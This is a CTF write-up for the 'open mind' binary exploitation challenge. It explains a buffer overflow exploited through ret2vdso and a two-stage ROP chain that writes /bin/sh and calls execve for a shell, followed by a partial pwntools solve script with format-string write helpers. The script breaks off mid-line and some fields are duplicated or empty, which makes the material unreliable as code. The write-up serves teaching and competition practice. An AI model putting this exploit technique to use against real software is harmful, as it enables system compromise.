# open mind

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CF124A2198AB387C`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: pwn/open_mind/solve/README.md
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/open_mind/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Description: "" The files open_mind and loader were provided.

## Concept

Description: "" The files open_mind and loader were provided.

## Objective

Reproduce the documented solution for open mind and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: Writeup

We have a bufferoverflow in open_mind with: No glibc No gadgets No shellcode jumps in stack No ret2dlresolve If we had ASLR off then ret2vdso (or ret2ld?? I don't really know if that's possible) is possible. In the loader we can dump the memory of the current processus, even if it seems useless, the vdso is actually the same for every processus! Now ret2vdso + a two stages ropchain (write /bin/sh\x00 in bss then syscall execve) will give us a shell. This is the solve for the vdso dumped from the

**Expected:** from pwn import *
import os

exe = './loader'
try:
    elf = context.binary = ELF(exe, checksec=False)
except:
    elf = None

def start(argv=[], *a, **kw):
    if args.GDB:
        if not elf: return
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        if args.SSL:
            return remote(sys.argv[1], sys.argv[2], ssl=True, *a, **kw)
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

def send_payload(payload):
    io.sendline(payload)
    return io.recvline()

def write2(target, value, offset):
    value &= 0xFFFF
    payload = fmtstr_payload(
        offset,
        {target: value},
        write_size='short'
    )
    send_payload(payload)
    return

def parse_hex(leak_bytes):
    try:
        leak_str = leak_bytes.strip()
        return int(leak_str, 16)
    except (ValueError, AttributeError, TypeError):
        print(f"Erreur: Impossible de convertir {leak_bytes} en

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `pwn/open_mind/solve/README.md`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/open_mind/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
